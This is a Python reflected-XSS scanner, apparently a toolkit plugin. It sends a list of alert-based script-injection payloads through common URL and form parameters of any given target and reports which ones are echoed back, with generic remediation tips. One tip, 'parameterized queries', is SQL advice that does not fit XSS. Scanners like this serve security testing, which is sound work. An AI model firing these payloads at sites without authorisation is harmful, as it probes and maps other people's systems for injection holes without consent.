import requests
import urllib.parse
from concurrent.futures import ThreadPoolExecutor
import re

def run(target):
    # XSS payloads for testing
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "'\"><script>alert('XSS')</script>",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<keygen onfocus=alert('XSS') autofocus>",
        "<video><source onerror=alert('XSS')>",
        "<audio src=x onerror=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
    ]
    
    # Common parameters to test
    common_params = [
        'q', 'search', 'query', 'keyword', 'term', 'name', 'user', 'username',
        'email', 'message', 'comment', 'text', 'data', 'input', 'value',
        'id', 'page', 'url', 'redirect', 'return', 'callback', 'jsonp'
    ]
    
    vulnerabilities = []
    
    def test_xss_payload(url, param, payload):
        try:
            # Test GET method
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            response = requests.get(test_url, timeout=5, allow_redirects=False)
            
            if payload in response.text:
                return {
                    'url': test_url,
                    'parameter': param,
                    'payload': payload,
                    'method': 'GET',
                    'vulnerable': True,
                    'response_snippet': response.text[:200] + '...' if len(response.text) > 200 else response.text
                }
            
            # Test POST method
            post_data = {param: payload}
            response = requests.post(url, data=post_data, timeout=5, allow_redirects=False)
            
            if payload in response.text:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'method': 'POST',
                    'vulnerable': True,
                    'response_snippet': response.text[:200] + '...' if len(response.text) > 200 else response.text
                }
                
        except Exception as e:
            pass
        
        return None
    
    # Ensure target has protocol
    if not target.startswith(('http://', 'https://')):
        target = f"http://{target}"
    
    # Test each parameter with each payload
    test_cases = []
    for param in common_params:
        for payload in xss_payloads:
            test_cases.append((target, param, payload))
    
    # Use threading for faster testing
    with ThreadPoolExecutor(max_workers=10) as executor:
        results = executor.map(lambda case: test_xss_payload(*case), test_cases)
        vulnerabilities = [result for result in results if result is not None]
    
    if vulnerabilities:
        result = f"""
══════════════════════════════════════════════════
🔍 XSS VULNERABILITY SCAN REPORT
══════════════════════════════════════════════════
🎯 Target: {target}
📊 Payloads Tested: {len(xss_payloads)}
📋 Parameters Tested: {len(common_params)}
🚨 Vulnerabilities Found: {len(vulnerabilities)}

🔴 VULNERABLE ENDPOINTS:
"""
        for vuln in vulnerabilities:
            result += f"""
   ⚠️  VULNERABILITY DETECTED
   URL: {vuln['url']}
   Parameter: {vuln['parameter']}
   Method: {vuln['method']}
   Payload: {vuln['payload']}
   Response: {vuln['response_snippet']}
   {'─' * 50}
"""
        
        result += f"""
🛡️ REMEDIATION RECOMMENDATIONS:
   • Implement proper input validation
   • Use output encoding/escaping
   • Apply Content Security Policy (CSP)
   • Sanitize user inputs
   • Use parameterized queries

⚠️  WARNING: These are potential vulnerabilities.
    Manual verification is recommended.
══════════════════════════════════════════════════
"""
        return result
    else:
        return f"""
══════════════════════════════════════════════════
🔍 XSS VULNERABILITY SCAN REPORT
══════════════════════════════════════════════════
🎯 Target: {target}
📊 Payloads Tested: {len(xss_payloads)}
📋 Parameters Tested: {len(common_params)}
✅ Result: No obvious XSS vulnerabilities detected

📝 Note: This is a basic scan. Advanced XSS vulnerabilities
         may require manual testing or specialized tools.
         
🔍 Consider testing:
   • DOM-based XSS
   • Stored XSS in forms
   • Reflected XSS in custom parameters
   • Filter bypass techniques
══════════════════════════════════════════════════
"""